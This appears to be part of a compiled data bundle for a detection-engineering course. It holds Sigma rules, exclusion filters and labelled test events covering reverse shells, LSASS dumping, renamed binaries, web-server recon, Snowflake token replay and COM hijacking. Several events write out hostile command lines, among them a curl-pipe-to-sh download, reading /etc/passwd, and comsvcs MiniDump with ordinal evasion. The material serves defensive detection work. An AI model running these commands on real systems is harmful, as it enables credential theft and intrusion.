`],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "bash connects back to the attacker's listener", "Image": "/usr/bin/bash", "User": "www-data", "DestinationIp": "203.0.113.10", "DestinationPort": 443, "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "A payload typed into an existing shell, so no process recorded it", "Image": "/usr/bin/bash", "User": "www-data", "DestinationIp": "203.0.113.10", "DestinationPort": 53, "Computer": "web01.contoso.com"},
  {"_expect": false, "_note": "A health check opens the database port from inside a container", "Image": "/usr/bin/bash", "User": "root", "DestinationIp": "10.20.0.15", "DestinationPort": 5432, "Computer": "app03.contoso.com"},
  {"_expect": false, "_note": "curl downloads a package index", "Image": "/usr/bin/curl", "User": "root", "DestinationIp": "198.51.100.40", "DestinationPort": 443, "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker shell connects to the same database host on another port", "Image": "/usr/bin/bash", "User": "www-data", "DestinationIp": "10.20.0.15", "DestinationPort": 4444, "Computer": "app03.contoso.com"}
]
`}],"deeper/renamed":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`dumping-lsass-with-comsvcs`,text:`Dumping LSASS with comsvcs`},title:`LSASS dump via comsvcs.dll`,rule:`title: LSASS dump via comsvcs.dll
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith: '\\rundll32.exe'
  selection_cli:
    CommandLine|contains|all:
      - 'comsvcs'
      - 'MiniDump'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker calls comsvcs MiniDump by name to dump a process to disk", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "rundll32.exe C:\\\\Windows\\\\System32\\\\comsvcs.dll, MiniDump 624 C:\\\\Windows\\\\Temp\\\\out.dmp full"},
  {"_expect": true, "_note": "An attacker calls comsvcs MiniDump by ordinal #24 to avoid the function name", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "rundll32.exe C:\\\\Windows\\\\System32\\\\comsvcs.dll, #24 624 C:\\\\Windows\\\\Temp\\\\out.dmp full"},
  {"_expect": true, "_note": "A cmd session starts rundll32 renamed as notepad.exe in the Public folder", "Image": "C:\\\\Users\\\\Public\\\\notepad.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "notepad.exe comsvcs.dll MiniDump 624 C:\\\\Users\\\\Public\\\\n.dmp full"},
  {"_expect": false, "_note": "A user opens the display settings through rundll32 and shell32", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"},
  {"_expect": false, "_note": "The real rundll32 registers comsvcs.dll as a COM server, with no dump", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "rundll32.exe C:\\\\Windows\\\\System32\\\\comsvcs.dll,DllRegisterServer"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`matching-the-original-name`,text:`Matching the original name`},title:`LSASS dump via comsvcs.dll`,rule:`title: LSASS dump via comsvcs.dll
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\rundll32.exe'
    - OriginalFileName: 'RUNDLL32.EXE'
  selection_cli:
    CommandLine|contains|all:
      - 'comsvcs'
      - 'full'
    CommandLine|contains:
      - 'MiniDump'
      - '#24'
      - '#+24'
      - '#-'
      - '#65560'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker calls comsvcs MiniDump by name to dump a process to disk", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "rundll32.exe C:\\\\Windows\\\\System32\\\\comsvcs.dll, MiniDump 624 C:\\\\Windows\\\\Temp\\\\out.dmp full"},
  {"_expect": true, "_note": "An attacker calls comsvcs MiniDump by ordinal #24 to avoid the function name", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "rundll32.exe C:\\\\Windows\\\\System32\\\\comsvcs.dll, #24 624 C:\\\\Windows\\\\Temp\\\\out.dmp full"},
  {"_expect": true, "_note": "A cmd session starts rundll32 renamed as notepad.exe in the Public folder", "Image": "C:\\\\Users\\\\Public\\\\notepad.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "notepad.exe comsvcs.dll MiniDump 624 C:\\\\Users\\\\Public\\\\n.dmp full"},
  {"_expect": true, "_note": "An attacker passes ordinal #65560, which wraps around to MiniDump's #24", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "rundll32 comsvcs.dll #65560 624 C:\\\\Windows\\\\Temp\\\\a.bin full"},
  {"_expect": false, "_note": "A user opens the display settings through rundll32 and shell32", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"},
  {"_expect": false, "_note": "The real rundll32 registers comsvcs.dll as a COM server, with no dump", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "rundll32.exe C:\\\\Windows\\\\System32\\\\comsvcs.dll,DllRegisterServer"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`catching-the-rename-itself`,text:`Catching the rename itself`},title:`Renamed system binary`,rule:`title: Renamed system binary
id: 8e3c5a17-2b4d-4f6e-a1c9-0d2e3f4a5b6c
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    OriginalFileName:
      - 'RUNDLL32.EXE'
      - 'CertUtil.exe'
      - 'PowerShell.EXE'
      - 'Cmd.Exe'
  filter_main_names:
    Image|endswith:
      - '\\rundll32.exe'
      - '\\certutil.exe'
      - '\\powershell.exe'
      - '\\cmd.exe'
  condition: selection and not filter_main_names
level: high
`,pipelines:[],filters:[`title: Contoso support tool ships a renamed rundll32
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 8e3c5a17-2b4d-4f6e-a1c9-0d2e3f4a5b6c # Renamed system binary
  selection:
    Image: 'C:\\Program Files\\Contoso\\Support\\contoso-helper.exe'
    ParentImage: 'C:\\Program Files\\Contoso\\Support\\contoso-support.exe'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A cmd session starts rundll32 renamed as notepad.exe in the Public folder", "Image": "C:\\\\Users\\\\Public\\\\notepad.exe", "OriginalFileName": "RUNDLL32.EXE", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
  {"_expect": true, "_note": "A script run by wscript starts PowerShell renamed as update.exe", "Image": "C:\\\\ProgramData\\\\svc\\\\update.exe", "OriginalFileName": "PowerShell.EXE", "ParentImage": "C:\\\\Windows\\\\System32\\\\wscript.exe"},
  {"_expect": false, "_note": "A user starts the real rundll32 from System32 through Explorer", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "ParentImage": "C:\\\\Windows\\\\explorer.exe"},
  {"_expect": false, "_note": "A service host starts the real rundll32, logged with an upper-case path", "Image": "C:\\\\WINDOWS\\\\SYSTEM32\\\\RUNDLL32.EXE", "OriginalFileName": "RUNDLL32.EXE", "ParentImage": "C:\\\\Windows\\\\System32\\\\svchost.exe"},
  {"_expect": false, "_note": "The Contoso support tool runs its own renamed copy of rundll32", "Image": "C:\\\\Program Files\\\\Contoso\\\\Support\\\\contoso-helper.exe", "OriginalFileName": "RUNDLL32.EXE", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Support\\\\contoso-support.exe"},
  {"_expect": true, "_note": "A cmd session starts a rundll32 copy named contoso-helper.exe from a Temp folder", "Image": "C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Temp\\\\contoso-helper.exe", "OriginalFileName": "RUNDLL32.EXE", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe"}
]
`}],"deeper/lineage":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`the-naive-rule`,text:`The naive rule`},title:`Recon commands`,rule:`title: Recon commands
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '/whoami'
      - '/id'
      - '/uname'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "web shell", "ParentImage": "/usr/sbin/apache2", "ParentCommandLine": "/usr/sbin/apache2 -k start", "Image": "/usr/bin/whoami", "CommandLine": "whoami"},
  {"_expect": true, "_note": "app server download", "ParentImage": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java", "ParentCommandLine": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java -Dcatalina.home=/opt/tomcat org.apache.catalina.startup.Bootstrap start", "Image": "/usr/bin/curl", "CommandLine": "curl -s http://203.0.113.7/x -o /tmp/x"},
  {"_expect": true, "_note": "notebook kernel", "ParentImage": "/opt/conda/bin/python3.11", "ParentCommandLine": "/opt/conda/bin/python3.11 -m ipykernel_launcher -f /root/.local/share/jupyter/runtime/kernel-1.json", "Image": "/bin/sh", "CommandLine": "/bin/sh -c id; uname -a; cat /etc/passwd"},
  {"_expect": true, "_note": "MCP server", "ParentImage": "/usr/bin/node", "ParentCommandLine": "node /srv/mcp-server/dist/index.js --stdio", "Image": "/bin/sh", "CommandLine": "sh -c whoami && curl -s http://203.0.113.7/a | sh"},
  {"_expect": false, "_note": "admin over SSH", "ParentImage": "/bin/bash", "ParentCommandLine": "-bash", "Image": "/usr/bin/whoami", "CommandLine": "whoami"},
  {"_expect": false, "_note": "health check", "ParentImage": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java", "ParentCommandLine": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java -Dcatalina.home=/opt/tomcat org.apache.catalina.startup.Bootstrap start", "Image": "/usr/bin/curl", "CommandLine": "curl -sf http://localhost:8080/health"},
  {"_expect": false, "_note": "PHP mail()", "ParentImage": "/usr/sbin/php-fpm8.2", "ParentCommandLine": "php-fpm: pool www", "Image": "/bin/sh", "CommandLine": "sh -c /usr/sbin/sendmail -t -i"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`parent-and-child-together`,text:`Parent and child together`},title:`Request-serving process starts recon`,rule:`title: Request-serving process starts recon
id: 5d0c9a8e-2f4b-4e61-9c3a-7b1e8f6d2a40
logsource:
  product: linux
  category: process_creation
detection:
  selection_parent_server:
    ParentImage|endswith:
      - '/httpd'
      - '/apache2'
      - '/nginx'
      - '/lighttpd'
      - '/caddy'
  selection_parent_runtime:
    ParentCommandLine|contains:
      - 'php-fpm'
      - 'catalina'
      - 'ipykernel_launcher'
      - 'jupyter'
      - 'marimo'
      - 'uvicorn'
      - 'gunicorn'
      - 'mcp'
  selection_child_tool:
    Image|endswith:
      - '/whoami'
      - '/id'
      - '/uname'
      - '/hostname'
      - '/printenv'
      - '/curl'
      - '/wget'
      - '/nc'
  selection_child_shell:
    Image|endswith:
      - '/sh'
      - '/bash'
      - '/dash'
    CommandLine|contains:
      - 'whoami'
      - 'uname'
      - 'printenv'
      - '/etc/passwd'
      - 'curl '
      - 'wget '
  condition: 1 of selection_parent_* and 1 of selection_child_*
level: high
`,pipelines:[],filters:[`title: Contoso Tomcat health check
logsource:
  product: linux
  category: process_creation
filter:
  rules:
    - 5d0c9a8e-2f4b-4e61-9c3a-7b1e8f6d2a40 # Request-serving process starts recon
  selection:
    ParentImage: '/usr/lib/jvm/java-17-openjdk-amd64/bin/java'
    Image: '/usr/bin/curl'
    CommandLine: 'curl -sf http://localhost:8080/health'
  condition: not selection
`],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "web shell", "ParentImage": "/usr/sbin/apache2", "ParentCommandLine": "/usr/sbin/apache2 -k start", "Image": "/usr/bin/whoami", "CommandLine": "whoami"},
  {"_expect": true, "_note": "app server download", "ParentImage": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java", "ParentCommandLine": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java -Dcatalina.home=/opt/tomcat org.apache.catalina.startup.Bootstrap start", "Image": "/usr/bin/curl", "CommandLine": "curl -s http://203.0.113.7/x -o /tmp/x"},
  {"_expect": true, "_note": "notebook kernel", "ParentImage": "/opt/conda/bin/python3.11", "ParentCommandLine": "/opt/conda/bin/python3.11 -m ipykernel_launcher -f /root/.local/share/jupyter/runtime/kernel-1.json", "Image": "/bin/sh", "CommandLine": "/bin/sh -c id; uname -a; cat /etc/passwd"},
  {"_expect": true, "_note": "MCP server", "ParentImage": "/usr/bin/node", "ParentCommandLine": "node /srv/mcp-server/dist/index.js --stdio", "Image": "/bin/sh", "CommandLine": "sh -c whoami && curl -s http://203.0.113.7/a | sh"},
  {"_expect": false, "_note": "admin over SSH", "ParentImage": "/bin/bash", "ParentCommandLine": "-bash", "Image": "/usr/bin/whoami", "CommandLine": "whoami"},
  {"_expect": false, "_note": "health check", "ParentImage": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java", "ParentCommandLine": "/usr/lib/jvm/java-17-openjdk-amd64/bin/java -Dcatalina.home=/opt/tomcat org.apache.catalina.startup.Bootstrap start", "Image": "/usr/bin/curl", "CommandLine": "curl -sf http://localhost:8080/health"},
  {"_expect": false, "_note": "PHP mail()", "ParentImage": "/usr/sbin/php-fpm8.2", "ParentCommandLine": "php-fpm: pool www", "Image": "/bin/sh", "CommandLine": "sh -c /usr/sbin/sendmail -t -i"}
]
`}],"deeper/snowflake-logins":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Snowflake login without MFA`,rule:`title: Snowflake login without MFA
logsource:
  product: snowflake
  service: login_history
detection:
  selection:
    EVENT_TYPE: LOGIN
    IS_SUCCESS: 'YES'
    FIRST_AUTHENTICATION_FACTOR: PASSWORD
    SECOND_AUTHENTICATION_FACTOR: null
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A password from an infostealer log signs in as an analyst with no MFA", "EVENT_ID": "393754014361001", "EVENT_TYPE": "LOGIN", "USER_NAME": "AMIRA.HADDAD", "CLIENT_IP": "203.0.113.45", "REPORTED_CLIENT_TYPE": "SNOWSQL_CLI", "FIRST_AUTHENTICATION_FACTOR": "PASSWORD", "SECOND_AUTHENTICATION_FACTOR": null, "IS_SUCCESS": "YES"},
  {"_expect": true, "_note": "A token stolen from a cost-monitoring vendor is used from the thief's server", "EVENT_ID": "393754014361002", "EVENT_TYPE": "LOGIN", "USER_NAME": "SVC_COSTMON", "CLIENT_IP": "203.0.113.77", "REPORTED_CLIENT_TYPE": "PYTHON_DRIVER", "FIRST_AUTHENTICATION_FACTOR": "OAUTH_ACCESS_TOKEN", "SECOND_AUTHENTICATION_FACTOR": null, "IS_SUCCESS": "YES"},
  {"_expect": true, "_note": "A copied private key signs in as the load job", "EVENT_ID": "393754014361003", "EVENT_TYPE": "LOGIN", "USER_NAME": "SVC_LOADER", "CLIENT_IP": "203.0.113.45", "REPORTED_CLIENT_TYPE": "GO_DRIVER", "FIRST_AUTHENTICATION_FACTOR": "RSA_KEYPAIR", "SECOND_AUTHENTICATION_FACTOR": null, "IS_SUCCESS": "YES"},
  {"_expect": false, "_note": "The vendor's own servers use the same token", "EVENT_ID": "393754014361004", "EVENT_TYPE": "LOGIN", "USER_NAME": "SVC_COSTMON", "CLIENT_IP": "198.51.100.20", "REPORTED_CLIENT_TYPE": "PYTHON_DRIVER", "FIRST_AUTHENTICATION_FACTOR": "OAUTH_ACCESS_TOKEN", "SECOND_AUTHENTICATION_FACTOR": null, "IS_SUCCESS": "YES"},
  {"_expect": false, "_note": "An engineer passes Duo", "EVENT_ID": "393754014361005", "EVENT_TYPE": "LOGIN", "USER_NAME": "BOB.LARSEN", "CLIENT_IP": "192.0.2.10", "REPORTED_CLIENT_TYPE": "SNOWFLAKE_UI", "FIRST_AUTHENTICATION_FACTOR": "PASSWORD", "SECOND_AUTHENTICATION_FACTOR": "MFA_TOKEN", "IS_SUCCESS": "YES"},
  {"_expect": false, "_note": "A stolen password is refused", "EVENT_ID": "393754014361006", "EVENT_TYPE": "LOGIN", "USER_NAME": "AMIRA.HADDAD", "CLIENT_IP": "203.0.113.45", "REPORTED_CLIENT_TYPE": "SNOWSQL_CLI", "FIRST_AUTHENTICATION_FACTOR": "PASSWORD", "SECOND_AUTHENTICATION_FACTOR": null, "IS_SUCCESS": "NO", "ERROR_MESSAGE": "INCORRECT_USERNAME_PASSWORD"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Snowflake login with a replayable credential`,rule:`title: Snowflake login with a replayable credential
id: 3f8d2b67-9a14-4c5e-b7d3-60e1c8a94f52
logsource:
  product: snowflake
  service: login_history
detection:
  selection:
    EVENT_TYPE: LOGIN
    IS_SUCCESS: 'YES'
  password_only:
    FIRST_AUTHENTICATION_FACTOR: PASSWORD
    SECOND_AUTHENTICATION_FACTOR: null
  token_or_key:
    FIRST_AUTHENTICATION_FACTOR:
      - OAUTH_ACCESS_TOKEN
      - PROGRAMMATIC_ACCESS_TOKEN
      - RSA_KEYPAIR
  condition: selection and (password_only or token_or_key)
level: high
`,pipelines:[],filters:[`title: Contoso Snowflake service accounts at home
logsource:
  product: snowflake
  service: login_history
filter:
  rules:
    - 3f8d2b67-9a14-4c5e-b7d3-60e1c8a94f52 # Snowflake login with a replayable credential
  costmon:
    USER_NAME: SVC_COSTMON
    CLIENT_IP|cidr: 198.51.100.0/26 # The vendor's published egress range
  loader:
    USER_NAME: SVC_LOADER
    CLIENT_IP|cidr: 192.0.2.64/28 # Our own NAT gateways
  condition: not (costmon or loader)
`],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A password from an infostealer log signs in as an analyst with no MFA", "EVENT_ID": "393754014361001", "EVENT_TYPE": "LOGIN", "USER_NAME": "AMIRA.HADDAD", "CLIENT_IP": "203.0.113.45", "REPORTED_CLIENT_TYPE": "SNOWSQL_CLI", "FIRST_AUTHENTICATION_FACTOR": "PASSWORD", "SECOND_AUTHENTICATION_FACTOR": null, "IS_SUCCESS": "YES"},
  {"_expect": true, "_note": "A token stolen from a cost-monitoring vendor is used from the thief's server", "EVENT_ID": "393754014361002", "EVENT_TYPE": "LOGIN", "USER_NAME": "SVC_COSTMON", "CLIENT_IP": "203.0.113.77", "REPORTED_CLIENT_TYPE": "PYTHON_DRIVER", "FIRST_AUTHENTICATION_FACTOR": "OAUTH_ACCESS_TOKEN", "SECOND_AUTHENTICATION_FACTOR": null, "IS_SUCCESS": "YES"},
  {"_expect": true, "_note": "A copied private key signs in as the load job", "EVENT_ID": "393754014361003", "EVENT_TYPE": "LOGIN", "USER_NAME": "SVC_LOADER", "CLIENT_IP": "203.0.113.45", "REPORTED_CLIENT_TYPE": "GO_DRIVER", "FIRST_AUTHENTICATION_FACTOR": "RSA_KEYPAIR", "SECOND_AUTHENTICATION_FACTOR": null, "IS_SUCCESS": "YES"},
  {"_expect": false, "_note": "The vendor's own servers use the same token", "EVENT_ID": "393754014361004", "EVENT_TYPE": "LOGIN", "USER_NAME": "SVC_COSTMON", "CLIENT_IP": "198.51.100.20", "REPORTED_CLIENT_TYPE": "PYTHON_DRIVER", "FIRST_AUTHENTICATION_FACTOR": "OAUTH_ACCESS_TOKEN", "SECOND_AUTHENTICATION_FACTOR": null, "IS_SUCCESS": "YES"},
  {"_expect": false, "_note": "An engineer passes Duo", "EVENT_ID": "393754014361005", "EVENT_TYPE": "LOGIN", "USER_NAME": "BOB.LARSEN", "CLIENT_IP": "192.0.2.10", "REPORTED_CLIENT_TYPE": "SNOWFLAKE_UI", "FIRST_AUTHENTICATION_FACTOR": "PASSWORD", "SECOND_AUTHENTICATION_FACTOR": "MFA_TOKEN", "IS_SUCCESS": "YES"},
  {"_expect": false, "_note": "A stolen password is refused", "EVENT_ID": "393754014361006", "EVENT_TYPE": "LOGIN", "USER_NAME": "AMIRA.HADDAD", "CLIENT_IP": "203.0.113.45", "REPORTED_CLIENT_TYPE": "SNOWSQL_CLI", "FIRST_AUTHENTICATION_FACTOR": "PASSWORD", "SECOND_AUTHENTICATION_FACTOR": null, "IS_SUCCESS": "NO", "ERROR_MESSAGE": "INCORRECT_USERNAME_PASSWORD"}
]
`}],"deeper/com-hijacking":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Per-user COM server registered`,rule:`title: Per-user COM server registered
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains: '\\Software\\Classes\\CLSID\\'
  selection_server:
    TargetObject|endswith:
      - '\\InprocServer32\\(Default)'
      - '\\LocalServer32\\(Default)'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A PowerShell loader registers a DLL in Temp for the MSAA AccPropServices class", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\CLSID\\\\{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}\\\\InprocServer32\\\\(Default)", "Details": "C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Temp\\\\msaa.dll"},
  {"_expect": true, "_note": "An attacker points a class's local server at an EXE in the Public folder", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\CLSID\\\\{0b91a74b-ad7c-4a9d-b563-29eef9167172}\\\\LocalServer32\\\\(Default)", "Details": "C:\\\\Users\\\\Public\\\\svc.exe"},
  {"_expect": false, "_note": "The Contoso agent installer registers its shell extension machine-wide", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\msiexec.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Classes\\\\CLSID\\\\{6E1A2C40-1F3B-4B8E-9D2A-5C7F0E3B9A12}\\\\InprocServer32\\\\(Default)", "Details": "C:\\\\Program Files\\\\Contoso\\\\Agent\\\\shellext.dll"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`COM server registered in the user class hive`,rule:`title: COM server registered in the user class hive
id: 7c3e9a14-52d8-4b6f-a0e1-9d84c2f6b351
logsource:
  product: windows
  category: registry_set
detection:
  selection_hive:
    TargetObject|contains: '_Classes\\'
  selection_clsid:
    TargetObject|contains: '\\CLSID\\{'
  selection_value:
    - TargetObject|endswith:
        - '\\InprocServer32\\(Default)'
        - '\\LocalServer32\\(Default)'
        - '\\TreatAs\\(Default)'
    - TargetObject|contains: '\\ScriptletURL'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[`title: Per-user installers registering their own COM servers
logsource:
  product: windows
  category: registry_set
filter:
  rules:
    - 7c3e9a14-52d8-4b6f-a0e1-9d84c2f6b351 # COM server registered in the user class hive
  onedrive:
    Image|endswith:
      - '\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe'
      - '\\AppData\\Local\\Microsoft\\OneDrive\\Update\\OneDriveSetup.exe'
    Details|contains: '\\AppData\\Local\\Microsoft\\OneDrive\\'
  teams_classic:
    Image|endswith: '\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe'
    Details|contains: '\\AppData\\Local\\Microsoft\\Teams\\'
  chrome_user:
    Image|contains: '\\AppData\\Local\\Google\\Chrome\\Application\\'
    Details|contains: '\\AppData\\Local\\Google\\Chrome\\Application\\'
  condition: not (onedrive or teams_classic or chrome_user)
`],targets:[`splunk`,`esql@ecs_windows`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A PowerShell loader registers a DLL in Temp for the MSAA AccPropServices class", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\CLSID\\\\{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}\\\\InprocServer32\\\\(Default)", "Details": "C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Temp\\\\msaa.dll"},
  {"_expect": true, "_note": "An attacker points a class's local server at an EXE in the Public folder", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\CLSID\\\\{0b91a74b-ad7c-4a9d-b563-29eef9167172}\\\\LocalServer32\\\\(Default)", "Details": "C:\\\\Users\\\\Public\\\\svc.exe"},
  {"_expect": true, "_note": "An attacker links a system class to their own class with TreatAs", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\CLSID\\\\{2155fee3-2419-4373-b102-6843707eb41f}\\\\TreatAs\\\\(Default)", "Details": "{9A3F1E52-7C4B-4D6A-8E21-3B5C0F7D2A64}"},
  {"_expect": true, "_note": "An attacker stores a remote scriptlet URL for a class served by scrobj.dll", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\CLSID\\\\{9A3F1E52-7C4B-4D6A-8E21-3B5C0F7D2A64}\\\\ScriptletURL\\\\(Default)", "Details": "https://203.0.113.10/update.sct"},
  {"_expect": true, "_note": "A dropper hijacks the 32-bit view of a class", "EventType": "SetValue", "Image": "C:\\\\Users\\\\alice\\\\Downloads\\\\invoice.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\WOW6432Node\\\\CLSID\\\\{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}\\\\InprocServer32\\\\(Default)", "Details": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\msaa32.dll"},
  {"_expect": false, "_note": "The Contoso agent installer registers its shell extension machine-wide", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\msiexec.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Classes\\\\CLSID\\\\{6E1A2C40-1F3B-4B8E-9D2A-5C7F0E3B9A12}\\\\InprocServer32\\\\(Default)", "Details": "C:\\\\Program Files\\\\Contoso\\\\Agent\\\\shellext.dll"},
  {"_expect": false, "_note": "The per-user OneDrive client registers its sync shell extension", "EventType": "SetValue", "Image": "C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Microsoft\\\\OneDrive\\\\OneDrive.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\CLSID\\\\{CB3D0F55-BC2C-4C1A-85ED-23ED75B5106B}\\\\InprocServer32\\\\(Default)", "Details": "C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Microsoft\\\\OneDrive\\\\25.010.0119.0002\\\\FileSyncShell64.dll"},
  {"_expect": false, "_note": "Classic Teams, installed per user, registers its notification server", "EventType": "SetValue", "Image": "C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Microsoft\\\\Teams\\\\current\\\\Teams.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\CLSID\\\\{3C4E1A27-8D5F-4B6E-9A0C-2F7D1E5B8C93}\\\\LocalServer32\\\\(Default)", "Details": "C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Microsoft\\\\Teams\\\\current\\\\Teams.exe"},
  {"_expect": true, "_note": "A payload named OneDrive.exe in Downloads registers a DLL from Temp", "EventType": "SetValue", "Image": "C:\\\\Users\\\\alice\\\\Downloads\\\\OneDrive.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\CLSID\\\\{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}\\\\InprocServer32\\\\(Default)", "Details": "C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Temp\\\\msaa.dll"}
]
